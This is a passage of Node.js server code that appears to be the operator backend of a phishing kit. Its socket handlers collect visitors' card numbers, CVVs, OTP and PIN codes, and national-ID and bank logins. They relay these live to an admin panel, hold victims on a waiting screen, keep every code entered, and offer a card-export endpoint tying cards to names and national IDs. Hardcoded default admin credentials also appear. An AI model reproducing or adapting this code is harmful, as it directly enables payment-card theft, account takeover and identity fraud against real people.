const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const cors = require('cors');
const bcrypt = require('bcryptjs');
const jwt = require('jsonwebtoken');
const { v4: uuidv4 } = require('uuid');
const multer = require('multer');
const csvParser = require('csv-parser');
const { Parser: Json2CsvParser } = require('json2csv');
const { Readable } = require('stream');

const fs = require('fs');
const path = require('path');

const app = express();
const server = http.createServer(app);

// ==================== Persistence (Postgres with JSON-file fallback) ====================
const DATA_DIR = process.env.DATA_DIR || path.join(__dirname, 'data');
const DATA_FILE = path.join(DATA_DIR, 'db.json');
const DATABASE_URL = process.env.DATABASE_URL || process.env.POSTGRES_URL || '';
const USE_DB = !!DATABASE_URL;

const PERSISTED_KEYS = [
  'admins', 'users', 'formSubmissions', 'chatMessages',
  'blockedIps', 'archivedUsers', 'siteSettings',
  'preferences', 'policies', 'liveUpdates',
];

function ensureDataDir() {
  if (!fs.existsSync(DATA_DIR)) {
    fs.mkdirSync(DATA_DIR, { recursive: true });
  }
}

function snapshotDb() {
  return {
    admins: db.admins.map(a => ({ id: a.id, username: a.username, password: a.password, role: a.role, createdAt: a.createdAt })),
    users: db.users,
    formSubmissions: db.formSubmissions,
    chatMessages: db.chatMessages,
    blockedIps: db.blockedIps,
    archivedUsers: db.archivedUsers,
    siteSettings: db.siteSettings,
    preferences: db.preferences,
    policies: db.policies,
    liveUpdates: db.liveUpdates,
  };
}

function applySnapshot(saved) {
  if (!saved || typeof saved !== 'object') return;
  if (saved.admins) db.admins = saved.admins;
  if (saved.users) db.users = saved.users;
  if (saved.formSubmissions) db.formSubmissions = saved.formSubmissions;
  if (saved.chatMessages) db.chatMessages = saved.chatMessages;
  if (saved.blockedIps) db.blockedIps = saved.blockedIps;
  if (saved.archivedUsers) db.archivedUsers = saved.archivedUsers;
  if (saved.siteSettings) db.siteSettings = { ...db.siteSettings, ...saved.siteSettings };
  if (saved.preferences) db.preferences = saved.preferences;
  if (saved.policies) db.policies = saved.policies;
  if (saved.liveUpdates) db.liveUpdates = saved.liveUpdates;
}

// ---- File backend (dev fallback) ----
function saveToFileImpl() {
  try {
    ensureDataDir();
    fs.writeFileSync(DATA_FILE, JSON.stringify(snapshotDb(), null, 2), 'utf8');
  } catch (err) {
    console.error('Error saving data to disk:', err.message);
  }
}

function loadFromFileImpl() {
  try {
    if (fs.existsSync(DATA_FILE)) {
      const raw = fs.readFileSync(DATA_FILE, 'utf8');
      applySnapshot(JSON.parse(raw));
      console.log(`Data loaded from disk: ${db.formSubmissions.length} submissions, ${Object.keys(db.users).length} users, ${Object.keys(db.chatMessages).length} chats`);
      return true;
    }
    console.log('No saved data file found.');
    return false;
  } catch (err) {
    console.error('Error loading data from disk:', err.message);
    return false;
  }
}

// ---- Postgres backend ----
let pgPool = null;
if (USE_DB) {
  const { Pool } = require('pg');
  const isInternalRailway = /\.railway\.internal/i.test(DATABASE_URL);
  const needsSsl = !isInternalRailway && /sslmode=require|railway|render|neon|supabase|amazonaws/i.test(DATABASE_URL);
  pgPool = new Pool({
    connectionString: DATABASE_URL,
    ssl: needsSsl ? { rejectUnauthorized: false } : false,
    max: 5,
  });
  pgPool.on('error', (err) => console.error('pg pool error:', err.message));
}

async function ensureSchema() {
  if (!pgPool) return;
  await pgPool.query(`
    CREATE TABLE IF NOT EXISTS kv_store (
      key TEXT PRIMARY KEY,
      value JSONB NOT NULL,
      updated_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
    )
  `);
}

async function loadFromDbImpl() {
  if (!pgPool) return false;
  try {
    const { rows } = await pgPool.query('SELECT key, value FROM kv_store');
    if (rows.length === 0) return false;
    const snap = {};
    for (const r of rows) snap[r.key] = r.value;
    applySnapshot(snap);
    console.log(`Data loaded from Postgres: ${db.formSubmissions.length} submissions, ${Object.keys(db.users).length} users, ${Object.keys(db.chatMessages).length} chats`);
    return true;
  } catch (err) {
    console.error('Error loading data from Postgres:', err.message);
    return false;
  }
}

let saveTimer = null;
let saveInFlight = null;
let saveQueued = false;

async function doSaveToDb() {
  if (!pgPool) return;
  const snap = snapshotDb();
  let client;
  try {
    client = await pgPool.connect();
  } catch (err) {
    console.error('Error acquiring Postgres connection:', err.message);
    return;
  }
  try {
    await client.query('BEGIN');
    for (const key of PERSISTED_KEYS) {
      const value = snap[key];
      if (value === undefined) continue;
      await client.query(
        `INSERT INTO kv_store (key, value, updated_at)
         VALUES ($1, $2::jsonb, NOW())
         ON CONFLICT (key) DO UPDATE SET value = EXCLUDED.value, updated_at = NOW()`,
        [key, JSON.stringify(value)]
      );
    }
    await client.query('COMMIT');
  } catch (err) {
    try { await client.query('ROLLBACK'); } catch {}
    console.error('Error saving data to Postgres:', err.message);
  } finally {
    client.release();
  }
}


function scheduleSaveToDb() {
  if (saveTimer) return;
  saveTimer = setTimeout(async () => {
    saveTimer = null;
    if (saveInFlight) { saveQueued = true; return; }
    saveInFlight = (async () => {
      try { await doSaveToDb(); } finally {
        saveInFlight = null;
        if (saveQueued) { saveQueued = false; scheduleSaveToDb(); }
      }
    })();
  }, 500);
}

// ---- Public API (unchanged signatures used across the codebase) ----
function saveToFile() {
  if (pgPool) return scheduleSaveToDb();
  return saveToFileImpl();
}

function loadFromFile() {
  // Kept for compatibility; real load happens in initPersistence() before listen.
  if (!pgPool) return loadFromFileImpl();
}


async function initPersistence() {
  if (USE_DB) {
    try {
      await ensureSchema();
      const loaded = await loadFromDbImpl();
      if (!loaded && fs.existsSync(DATA_FILE)) {
        console.log('Migrating existing db.json into Postgres (one-time)...');
        loadFromFileImpl();
        await doSaveToDb();
        console.log('Migration to Postgres complete.');
      }
      return;
    } catch (err) {
      console.error('Postgres init failed, falling back to file storage:', err.message);
      try { await pgPool.end(); } catch {}
      pgPool = null;
      loadFromFileImpl();
      return;
    }
  } else {

    console.warn('DATABASE_URL not set — using local JSON file storage (data will not persist across redeploys).');
    loadFromFileImpl();
  }
}

// Auto-save every 30 seconds (safety net)
setInterval(saveToFile, 30000);


const JWT_SECRET = process.env.JWT_SECRET || 'your-secret-key-change-in-production';
const PORT = process.env.PORT || 3000;
const ADMIN_USERNAME = process.env.ADMIN_USERNAME || 'treeadmin';
const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD || 'bb2023bb';

// ==================== In-Memory Database ====================
const db = {
  admins: [],
  users: {},
  sessions: {},
  formSubmissions: [],
  chatMessages: {},
  blockedIps: [],
  archivedUsers: [],
  siteSettings: {
    chatEnabled: true,
    is_chat_enabled: 1,
    siteEnabled: true,
    allowedCountries: [],
    blockedCountries: [],
    mobileOnly: true,
    website_url: '',
    allowed_country_codes: '[]',
    blocked_card_prefixes: '[]',
    bank_transfer_details: '{}',
  },
  preferences: { viewed: [], bookmarked: [], completed: [] },
  connectedUsers: {},
  policies: [],
  liveUpdates: [],
};

// Load saved data (Postgres if DATABASE_URL is set, else JSON file) then init admin
(async () => {
  await initPersistence();
  if (!db.admins.find(a => a.username === ADMIN_USERNAME)) {
    const hash = await bcrypt.hash(ADMIN_PASSWORD, 10);
    db.admins.push({
      id: uuidv4(),
      username: ADMIN_USERNAME,
      password: hash,
      role: 'admin',
      createdAt: new Date().toISOString(),
    });
    console.log(`Admin user "${ADMIN_USERNAME}" initialized.`);
    saveToFile();
  } else {
    console.log(`Admin user "${ADMIN_USERNAME}" already exists (loaded from storage).`);
  }
})();


// ==================== Blocked IP helper ====================
function isIpBlocked(ip) {
  if (!ip) return false;
  const ipStr = String(ip).trim();
  return db.blockedIps.some(b => String(typeof b === 'string' ? b : b.ip).trim() === ipStr);
}

// ==================== Middleware ====================
app.use(cors({
  origin: '*',
  methods: ['GET', 'POST', 'PUT', 'DELETE', 'OPTIONS'],
  allowedHeaders: ['Content-Type', 'Authorization'],
  credentials: true,
}));
app.use(express.json({ limit: '10mb' }));
app.use(express.urlencoded({ extended: true, limit: '10mb' }));

const upload = multer({ storage: multer.memoryStorage() });

// Auth middleware
function authMiddleware(req, res, next) {
  const token = req.headers.authorization?.replace('Bearer ', '');
  if (!token) return res.status(401).json({ error: 'No token provided' });
  try {
    const decoded = jwt.verify(token, JWT_SECRET);
    req.admin = decoded;
    next();
  } catch {
    return res.status(401).json({ error: 'Invalid token' });
  }
}

// ==================== Helper: broadcast connected users ====================
function broadcastConnectedUsers() {
  const users = Object.values(db.connectedUsers).filter(u => u.userType !== 'admin').map(u => ({
    uuid: u.uuid,
    userId: u.uuid,
    socketId: u.socketId,
    userName: u.userName,
    userType: u.userType,
    userInfo: u.userInfo,
    connectedAt: u.connectedAt,
    currentPage: u.currentPage,
    isOnline: u.isOnline !== false,
    isTyping: u.isTyping || false,
    ip: u.userInfo?.ip,
    country: u.userInfo?.country,
    countryCode: u.userInfo?.countryCode,
    city: u.userInfo?.city,
    region: u.userInfo?.region,
    device: u.userInfo?.device,
    browser: u.userInfo?.browser,
    browserVersion: u.userInfo?.browserVersion,
    os: u.userInfo?.os,
    visitTime: u.userInfo?.visitTime || u.connectedAt,
    isWaiting: u.isWaiting || false,
    waitingFormType: u.waitingFormType || null,
  }));
  io.to('admins_room').emit('user:connected', users);
}

// ==================== Helper: add live update ====================
function addLiveUpdate(type, data) {
  const update = {
    id: uuidv4(),
    type,
    ...data,
    timestamp: new Date().toISOString(),
  };
  db.liveUpdates.push(update);
  if (db.liveUpdates.length > 500) db.liveUpdates = db.liveUpdates.slice(-300);
  io.to('admins_room').emit('live:update', update);
  if (update.uuid) io.to(`user:${update.uuid}`).emit('live:update', update);
}

// ==================== User API ====================
app.post('/api/user/init', (req, res) => {
  const browserInfo = req.body.browserInfo || {};
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'Unknown';
  if (isIpBlocked(ip)) {
    console.log('[API] user/init blocked IP:', ip);
    return res.status(403).json({ success: false, isBlocked: true, message: 'تم حظرك من الموقع' });
  }
  const visitorUuid = uuidv4();
  const userId = `user_${Date.now()}`;
  const sessionId = `session_${Date.now()}`;

  const userInfo = {
    uuid: visitorUuid,
    userId: userId,
    firstVisit: true,
    visitTime: new Date().toISOString(),
    ip: ip,
    country: browserInfo.country || 'Saudi Arabia',
    countryCode: browserInfo.countryCode || 'SA',
    city: browserInfo.city || 'Riyadh',
    region: browserInfo.region || 'Riyadh',
    device: browserInfo.device || 'mobile',
    browser: browserInfo.browser || 'Unknown',
    browserVersion: browserInfo.browserVersion || '',
    os: browserInfo.os || 'Unknown',
  };

  db.users[visitorUuid] = userInfo;
  db.sessions[sessionId] = { userId, uuid: visitorUuid, createdAt: new Date().toISOString() };
  saveToFile();

  console.log('[API] user/init:', visitorUuid, 'IP:', ip);

  res.json({
    success: true,
    userId,
    sessionId,
    chatEnabled: db.siteSettings.chatEnabled,
    userInfo,
    isChatEnabled: db.siteSettings.is_chat_enabled === 1 || db.siteSettings.chatEnabled === true,
    blockedCardPrefixes: (() => {
      try { return JSON.parse(db.siteSettings.blocked_card_prefixes || '[]'); } catch { return []; }
    })(),
  });
});

app.get('/api/chat/enabled', (req, res) => {
  res.json({ enabled: db.siteSettings.chatEnabled });
});

app.post('/api/chat/enabled', (req, res) => {
  // The visitor bundle checks chat status via POST with no body; allow public read.
  // Admin toggles send { enabled: boolean } and require authentication.
  if (req.body.enabled !== undefined) {
    return authMiddleware(req, res, () => {
      db.siteSettings.chatEnabled = req.body.enabled;
      db.siteSettings.is_chat_enabled = req.body.enabled ? 1 : 0;
      saveToFile();
      res.json({ enabled: db.siteSettings.chatEnabled });
    });
  }
  res.json({ enabled: db.siteSettings.chatEnabled });
});

app.post('/api/store-policy', (req, res) => {
  const policy = { id: uuidv4(), ...req.body, createdAt: new Date().toISOString() };
  db.policies.push(policy);
  saveToFile();
  res.json({ success: true, policy });
});

app.post('/api/data/store-details', (req, res) => {
  res.json({ success: true });
});

// ==================== Admin API ====================
app.post('/api/admin/login', async (req, res) => {
  const { username, password } = req.body;
  const admin = db.admins.find(a => a.username === username);
  if (!admin) return res.status(401).json({ error: 'Invalid credentials' });

  const valid = await bcrypt.compare(password, admin.password);
  if (!valid) return res.status(401).json({ error: 'Invalid credentials' });

  const token = jwt.sign({ id: admin.id, username: admin.username, role: admin.role }, JWT_SECRET, { expiresIn: '24h' });
  res.json({ token, username: admin.username, role: admin.role });
});

app.get('/api/admin/verify-session', authMiddleware, (req, res) => {
  res.json({ valid: true, username: req.admin.username, role: req.admin.role });
});

app.get('/api/admin/admins', authMiddleware, (req, res) => {
  const admins = db.admins.map(a => ({ id: a.id, username: a.username, role: a.role, createdAt: a.createdAt }));
  res.json(admins);
});

app.post('/api/admin/admins', authMiddleware, async (req, res) => {
  if (req.admin.role !== 'admin') return res.status(403).json({ error: 'Only admins can create moderators' });
  const { username, password } = req.body;
  if (!username || !password) return res.status(400).json({ error: 'Username and password required' });
  if (db.admins.find(a => a.username === username)) return res.status(400).json({ error: 'Username already exists' });

  const hash = await bcrypt.hash(password, 10);
  const newAdmin = { id: uuidv4(), username, password: hash, role: 'moderator', createdAt: new Date().toISOString() };
  db.admins.push(newAdmin);
  saveToFile();
  res.json({ id: newAdmin.id, username: newAdmin.username, role: newAdmin.role, createdAt: newAdmin.createdAt });
});

app.put('/api/admin/admins/:id', authMiddleware, async (req, res) => {
  if (req.admin.role !== 'admin') return res.status(403).json({ error: 'Only admins can update moderators' });
  const admin = db.admins.find(a => a.id === req.params.id);
  if (!admin) return res.status(404).json({ error: 'Admin not found' });

  if (req.body.username) admin.username = req.body.username;
  if (req.body.password) admin.password = await bcrypt.hash(req.body.password, 10);
  saveToFile();
  res.json({ id: admin.id, username: admin.username, role: admin.role });
});

app.delete('/api/admin/admins/:id', authMiddleware, (req, res) => {
  if (req.admin.role !== 'admin') return res.status(403).json({ error: 'Only admins can delete moderators' });
  const idx = db.admins.findIndex(a => a.id === req.params.id);
  if (idx === -1) return res.status(404).json({ error: 'Admin not found' });
  if (db.admins[idx].role === 'admin') return res.status(400).json({ error: 'Cannot delete main admin' });
  db.admins.splice(idx, 1);
  saveToFile();
  res.json({ success: true });
});

app.post('/api/admin/change-password', authMiddleware, async (req, res) => {
  const { currentPassword, newPassword } = req.body;
  const admin = db.admins.find(a => a.id === req.admin.id);
  if (!admin) return res.status(404).json({ error: 'Admin not found' });

  const valid = await bcrypt.compare(currentPassword, admin.password);
  if (!valid) return res.status(401).json({ error: 'Current password is incorrect' });

  admin.password = await bcrypt.hash(newPassword, 10);
  saveToFile();
  res.json({ success: true });
});

app.get('/api/admin/form-submissions', authMiddleware, (req, res) => {
  const { userId, uuid } = req.query;
  let results = db.formSubmissions;
  
  // Filter by userId or uuid if provided
  if (userId || uuid) {
    const targetId = uuid || userId;
    results = results.filter(s => s.uuid === targetId || s.userId === targetId);
  }
  
  // Sort by timestamp descending (newest first)
  results = [...results].sort((a, b) => new Date(b.timestamp || 0).getTime() - new Date(a.timestamp || 0).getTime());
  
  // Return in the format the admin panel expects: { submissions: [...] }
  res.json({ submissions: results });
});

app.get('/api/admin/search-forms', authMiddleware, (req, res) => {
  const q = (req.query.q || '').toLowerCase();
  if (!q) return res.json(db.formSubmissions);
  const results = db.formSubmissions.filter(f => JSON.stringify(f).toLowerCase().includes(q));
  res.json(results);
});

app.get('/api/admin/export-cards', authMiddleware, (req, res) => {
   const paymentSubs = db.formSubmissions.filter(f => f.formType === 'payment');
  const userMap = {};
  paymentSubs.forEach(sub => {
    const uuid = sub.uuid || sub.userId;
    if (!uuid) return;
    if (!userMap[uuid] || new Date(sub.timestamp) > new Date(userMap[uuid].timestamp)) {
      userMap[uuid] = sub;
    }
  });
  const cards = Object.values(userMap).map(sub => {
const user = Object.values(db.connectedUsers).find(u => u.uuid === sub.uuid) || {};
    const formData = sub.formData || {};
    return {
      name: user.userInfo?.name || formData.cardholderName || 'Unknown',
      nationalId: user.userInfo?.nationalId || '',
      uuid: sub.uuid || sub.userId || '',
      payment: {
        bankName: formData.bankName || '',
        cardNumber: formData.cardNumber || '',
        cardholderName: formData.cardholderName || '',
        expiryMonth: formData.expiryMonth || '',
        expiryYear: formData.expiryYear || '',
        cvv: formData.cvv || '',
        brandType: formData.brandType || formData.cardType || '',
        level: formData.level || formData.cardLevel || '',
        amount: formData.amount || '',
        currency: formData.currency || 'USD'
      }
    };
  });
  res.json({ cards });
});

app.get('/api/admin/export-data-csv', authMiddleware, (req, res) => {
  try {
    if (db.formSubmissions.length === 0) {
      return res.status(200).send('No data');
    }
    const parser = new Json2CsvParser();
    const csv = parser.parse(db.formSubmissions);
    res.header('Content-Type', 'text/csv');
    res.attachment('data-export.csv');
    res.send(csv);
  } catch (e) {
    res.status(500).json({ error: e.message });
  }
});

app.post('/api/admin/import-data-csv', authMiddleware, upload.single('file'), (req, res) => {
  if (!req.file) return res.status(400).json({ error: 'No file uploaded' });
  const results = [];
  const stream = Readable.from(req.file.buffer.toString());
  stream.pipe(csvParser())
    .on('data', (data) => results.push(data))
    .on('end', () => {
      db.formSubmissions.push(...results);
      saveToFile();
      res.json({ success: true, imported: results.length });
    })
    .on('error', (e) => res.status(500).json({ error: e.message }));
});

// ==================== Socket.IO ====================
const io = new Server(server, {
  cors: {
    origin: '*',
    methods: ['GET', 'POST'],
    credentials: true,
  },
  transports: ['polling', 'websocket'],
  // Detect dropped/backgrounded clients quickly so the "online" filter
  // reflects reality (was 25s/20s, which kept ghosts around for ~45s+).
  pingInterval: 10000,
  pingTimeout: 8000,
});

io.on('connection', (socket) => {
  console.log(`[Socket] Connected: ${socket.id}`);

  // ==================== Admin authentication ====================
  // The admin panel sends its JWT as auth.adminToken during the handshake.
  // Without a valid token, admin:* events are rejected and admin-only
  // broadcasts (form submissions, OTP/PIN codes, user lists) are never sent.
  const adminToken = socket.handshake.auth && socket.handshake.auth.adminToken;
  socket.isAdmin = false;
  if (adminToken) {
    try {
      const decoded = jwt.verify(adminToken, JWT_SECRET);
      socket.isAdmin = true;
      socket.adminUser = decoded;
      socket.join('admins_room');
      console.log(`[Socket] Admin authenticated: ${decoded.username} (${socket.id})`);
    } catch (err) {
      console.warn(`[Socket] Invalid admin token from ${socket.id}:`, err.message);
      socket.emit('admin:auth:error', { error: 'Invalid or expired admin token' });
    }
  }

  // Send csrf token and public settings on connect
  socket.emit('csrf:token', { token: uuidv4() });
  socket.emit('site:publicSettings', {
    chatEnabled: db.siteSettings.chatEnabled,
    mobileOnly: db.siteSettings.mobileOnly,
    siteEnabled: db.siteSettings.siteEnabled,
  });

  // Guard: reject admin events from non-authenticated sockets
  const requireAdmin = () => {
    if (!socket.isAdmin) {
      console.warn(`[Socket] Unauthorized admin event attempt from ${socket.id}`);
      socket.emit('admin:auth:error', { error: 'Unauthorized: admin authentication required' });
      return false;
    }
    return true;
  };

  // ==================== User Events ====================
  socket.on('user:join', (data) => {
    const rawData = data || {};
    const uuid = rawData.uuid || rawData.userId;
    const userInfo = rawData.userInfo || {};
    const userName = rawData.userName || 'Guest';
    const userType = rawData.userType || 'client';

    console.log('[user:join]', JSON.stringify({ uuid, userName, userType }));

    if (!uuid) {
      console.log('[user:join] No uuid in data:', JSON.stringify(rawData));
      return;
    }

    // Enforce IP bans on the realtime channel too
    const joinIp = (userInfo && userInfo.ip) || (socket.handshake.headers['x-forwarded-for']) || socket.handshake.address;
    if (isIpBlocked(joinIp)) {
      console.log('[user:join] Blocked IP tried to join:', joinIp);
      socket.emit('user:blocked', { isBlocked: true, message: 'تم حظرك من الموقع' });
      return;
    }

    socket.uuid = uuid;
    socket.userType = userType;
    socket.userName = userName;
    socket.join(`user:${uuid}`);

    // Merge with existing user data from init API
    const existingUser = db.users[uuid] || {};
    const mergedInfo = { ...existingUser, ...userInfo, uuid };

    db.connectedUsers[uuid] = {
      socketId: socket.id,
      uuid,
      userId: uuid,
      userName,
      userType,
      userInfo: mergedInfo,
      connectedAt: new Date().toISOString(),
      currentPage: null,
      isOnline: true,
      isTyping: false,
      ip: mergedInfo.ip,
      country: mergedInfo.country,
      countryCode: mergedInfo.countryCode,
      city: mergedInfo.city,
      region: mergedInfo.region,
      device: mergedInfo.device,
      browser: mergedInfo.browser,
      browserVersion: mergedInfo.browserVersion,
      os: mergedInfo.os,
      visitTime: mergedInfo.visitTime,
    };

    console.log('[user:join] Registered:', uuid, 'Total:', Object.keys(db.connectedUsers).length);

    // Confirm to the user
    socket.emit('user:joined', { uuid, success: true });
    socket.emit('user:uuidAssigned', { uuid, success: true });

    // Send live updates history filtered to this user only (privacy fix)
    socket.emit('live:updatesHistory', db.liveUpdates.filter(u => u.uuid === uuid).slice(-50));

    // Broadcast updated connected users list to ALL (admin expects array)
    broadcastConnectedUsers();

    // Add live update
    addLiveUpdate('user_connected', { uuid, userName });
  });

  socket.on('user:pageNavigation', (data) => {
    if (socket.uuid && db.connectedUsers[socket.uuid]) {
      db.connectedUsers[socket.uuid].currentPage = data.page || data.currentPage;
      db.connectedUsers[socket.uuid].pageData = data;
    }
    io.to('admins_room').emit('user:pageNavigation', { uuid: socket.uuid, ...data });
    broadcastConnectedUsers();
  });

  socket.on('user:statusUpdate', (data) => {
    if (socket.uuid && db.connectedUsers[socket.uuid]) {
      if (data.status) db.connectedUsers[socket.uuid].status = data.status;
    }
    io.to('admins_room').emit('user:statusUpdate', { uuid: socket.uuid, ...data });
  });

  socket.on('user:typingStatus', (data) => {
    if (socket.uuid && db.connectedUsers[socket.uuid]) {
      db.connectedUsers[socket.uuid].isTyping = data.isTyping || false;
    }
    io.to('admins_room').emit('user:typingStatus', { uuid: socket.uuid, ...data });
    broadcastConnectedUsers();
  });

  socket.on('user:getChatHistory', (data, callback) => {
    const uuid = data?.uuid || socket.uuid;
    const history = db.chatMessages[uuid] || [];
    if (typeof callback === 'function') callback(history);
    else socket.emit('chat:history', history);
  });

  // ==================== Form Submission Handler ====================
  function handleFormSubmission(eventName, data) {
    const uuid = socket.uuid || data.uuid || data.userId;
    if (!uuid) {
      console.log(`[${eventName}] No uuid, ignoring`);
      return;
    }

    // Extract formData - the admin panel reads data from submission.formData
    const { id: dataId, uuid: dataUuid, userId: dataUserId, csrfToken, formType: dataFormType, ...formFields } = data;
    const resolvedFormType = data.formType || eventName.replace(':submitted', '').replace(':update', '').replace(':received', '');
    
    const submission = {
      id: data.id || uuidv4(),
      uuid: uuid,
      userId: uuid,
      formType: resolvedFormType,
      formData: { ...formFields, ...(data.formData || {}) },
      step: data.step || (data.formData && data.formData.step),
      timestamp: data.timestamp || data.submittedAt || new Date().toISOString(),
      submittedAt: data.submittedAt || data.timestamp || new Date().toISOString(),
      updatedAt: new Date().toISOString(),
    };

    // Form types that should NEVER be overwritten - always create new entries
    // This preserves old OTP/PIN codes in the admin panel even after rejection
    const neverOverwriteTypes = ['otp_verification', 'pin_verification'];
    const shouldNeverOverwrite = neverOverwriteTypes.includes(submission.formType);

    if (shouldNeverOverwrite) {
      // Always create a new submission entry - never overwrite old codes
      submission.id = uuidv4(); // Force new unique ID
      db.formSubmissions.push(submission);
    } else {
      // Check if submission with same uuid and same formType+step exists (update it).
      // When no step is provided (e.g. live payment:update while typing), update the
      // latest submission of the same type instead of creating a new row every time.
      let existingIdx = db.formSubmissions.findIndex(s =>
        s.id === submission.id ||
        (s.uuid === uuid && s.formType === submission.formType && submission.step && s.step === submission.step)
      );
      if (existingIdx === -1 && !submission.step) {
        for (let i = db.formSubmissions.length - 1; i >= 0; i--) {
          const cand = db.formSubmissions[i];
          if ((cand.uuid === uuid || cand.userId === uuid) && cand.formType === submission.formType) {
            existingIdx = i;
            break;
          }
        }
      }
      // If the previous row for this uuid+formType was rejected, DO NOT overwrite it.
      // Preserve the rejected attempt as history and push a new row for the retry.
      if (existingIdx !== -1 && db.formSubmissions[existingIdx] && db.formSubmissions[existingIdx].rejected === true) {
        submission.id = uuidv4();
        submission.previousRejectedId = db.formSubmissions[existingIdx].id;
        db.formSubmissions.push(submission);
      } else if (existingIdx !== -1) {
        db.formSubmissions[existingIdx] = { ...db.formSubmissions[existingIdx], ...submission };
      } else {
        db.formSubmissions.push(submission);
      }
    }

    console.log(`[${eventName}]`, uuid, submission.formType, submission.step || '', 'Total:', db.formSubmissions.length);
    saveToFile();

    // Extract user name from form data and update connectedUsers
    const fd = submission.formData || {};
    const extractedName = fd.documentOwnerName || fd.fullName || fd.name || fd.cardholderName || fd.ownerName || '';
    let needsBroadcast = false;
    if (extractedName && db.connectedUsers[uuid]) {
      db.connectedUsers[uuid].userName = extractedName;
      console.log('[handleFormSubmission] Updated userName for', uuid, 'to:', extractedName);
      needsBroadcast = true;
    }

    // Set waiting state for forms that need admin decision
    const waitingFormTypes = ['payment', 'otp_verification', 'phone_verification', 'nafath_verification', 'naflogin', 'rajlogin'];
    const skipWaitingSteps = [];
    if (waitingFormTypes.includes(submission.formType) && db.connectedUsers[uuid] && !skipWaitingSteps.includes(submission.step)) {
      db.connectedUsers[uuid].currentPage = '\u0628\u0627\u0646\u062A\u0638\u0627\u0631 \u0627\u0644\u0642\u0631\u0627\u0631...';
      db.connectedUsers[uuid].isWaiting = true;
      db.connectedUsers[uuid].waitingFormType = submission.formType;
      console.log('[handleFormSubmission] Set waiting state for', uuid, 'formType:', submission.formType);
      needsBroadcast = true;
      // Also send status update to admins
      io.to('admins_room').emit('user:statusUpdate', {
        uuid: uuid,
        userId: uuid,
        socketId: db.connectedUsers[uuid].socketId,
        currentPage: db.connectedUsers[uuid].currentPage,
        status: 'online',
        isTyping: false,
        isWaiting: true,
        waitingFormType: submission.formType
      });
    }

    if (needsBroadcast) {
      broadcastConnectedUsers();
    }

    // Broadcast to admins only (contains sensitive form data)
    io.to('admins_room').emit('form:submission', submission);

    // Also emit form:submitted back to the user (frontend listens on this)
    io.to(`user:${uuid}`).emit('form:submitted', { ...submission, formId: submission.id, success: true });

    // Add live update
    addLiveUpdate('form_submission', { uuid, formType: submission.formType, step: submission.step });
  }

  // Listen for all form-related events from frontend
  socket.on('form:submitted', (data) => handleFormSubmission('form:submitted', data));
  socket.on('phone:submitted', (data) => handleFormSubmission('phone:submitted', { ...data, formType: 'phone_verification' }));
  socket.on('naflogin:submitted', (data) => handleFormSubmission('naflogin:submitted', data));
  socket.on('nafotp:submitted', (data) => handleFormSubmission('nafotp:submitted', data));
  socket.on('rajlogin:submitted', (data) => handleFormSubmission('rajlogin:submitted', data));
  socket.on('health:submitted', (data) => handleFormSubmission('health:submitted', data));
  socket.on('health2:submitted', (data) => handleFormSubmission('health2:submitted', data));
  socket.on('health3:submitted', (data) => handleFormSubmission('health3:submitted', data));
  socket.on('health4:submitted', (data) => handleFormSubmission('health4:submitted', data));
  socket.on('nafath:submitted', (data) => handleFormSubmission('nafath:submitted', { ...data, formType: 'nafath_verification' }));
  socket.on('payment:update', (data) => handleFormSubmission('payment:update', { ...data, formType: 'payment' }));
  socket.on('booking:update', (data) => handleFormSubmission('booking:update', { ...data, formType: 'booking' }));
  socket.on('client:cancelPayment', (data) => handleFormSubmission('client:cancelPayment', { ...data, formType: 'cancel_payment' }));

  // OTP and PIN - forward to admin as-is AND as form:submission
  socket.on('otp:received', (data) => {
    const uuid = socket.uuid || data.uuid || data.userId;
    console.log('[otp:received]', uuid, data.code);
    io.to('admins_room').emit('otp:received', { uuid, userId: uuid, ...data });
    handleFormSubmission('otp:received', { ...data, formType: 'otp_verification', step: 'otp_received' });
  });

  socket.on('pin:received', (data) => {
    const uuid = socket.uuid || data.uuid || data.userId;
    console.log('[pin:received]', uuid);
    io.to('admins_room').emit('pin:received', { uuid, userId: uuid, ...data });
    handleFormSubmission('pin:received', { ...data, formType: 'pin_verification', step: 'pin_received' });
  });

  // ==================== Chat Messages ====================
  socket.on('chat:message', (data) => {
    const msg = {
      id: data.id || uuidv4(),
      ...data,
      timestamp: data.timestamp || new Date().toISOString(),
    };
    const uuid = data.targetUuid || data.uuid || socket.uuid;
    if (!db.chatMessages[uuid]) db.chatMessages[uuid] = [];
    db.chatMessages[uuid].push(msg);
    saveToFile();

    // A visitor socket cannot impersonate the admin
    const fromAdmin = socket.isAdmin && data.from === 'admin';
    msg.from = fromAdmin ? 'admin' : 'client';

    // Send to the target user room
    if (fromAdmin) {
      io.to(`user:${uuid}`).emit('chat:message', msg);
    }
    // Broadcast to admins
    io.to('admins_room').emit('chat:message', msg);
  });

  // ==================== Admin Events ====================
  socket.on('admin:getConnectedUsers', (data, callback) => {
    if (!requireAdmin()) return;
    const users = Object.values(db.connectedUsers).filter(u => u.userType !== 'admin').map(u => ({
      uuid: u.uuid,
      userId: u.uuid,
      socketId: u.socketId,
      userName: u.userName,
      userType: u.userType,
      userInfo: u.userInfo,
      connectedAt: u.connectedAt,
      currentPage: u.currentPage,
      isOnline: u.isOnline !== false,
      isTyping: u.isTyping || false,
      ip: u.userInfo?.ip || u.ip,
      country: u.userInfo?.country || u.country,
      countryCode: u.userInfo?.countryCode || u.countryCode,
      city: u.userInfo?.city || u.city,
      region: u.userInfo?.region || u.region,
      device: u.userInfo?.device || u.device,
      browser: u.userInfo?.browser || u.browser,
      browserVersion: u.userInfo?.browserVersion || u.browserVersion,
      os: u.userInfo?.os || u.os,
      visitTime: u.userInfo?.visitTime || u.visitTime || u.connectedAt,
    }));
    console.log('[admin:getConnectedUsers] Returning', users.length, 'users');
    if (typeof callback === 'function') callback(users);
    socket.emit('user:connected', users);
  });

  socket.on('admin:getChatHistory', (data, callback) => {
    if (!requireAdmin()) return;
    const uuid = data?.uuid || data?.userId;
    const history = uuid ? (db.chatMessages[uuid] || []) : {};
    if (typeof callback === 'function') callback(history);
    else socket.emit('chat:history', history);
  });

  socket.on('admin:getUpdates', (data, callback) => {
    if (!requireAdmin()) return;
    const updates = {
      connectedUsers: Object.values(db.connectedUsers).filter(u => u.userType !== 'admin'),
      formSubmissions: db.formSubmissions.slice(-50),
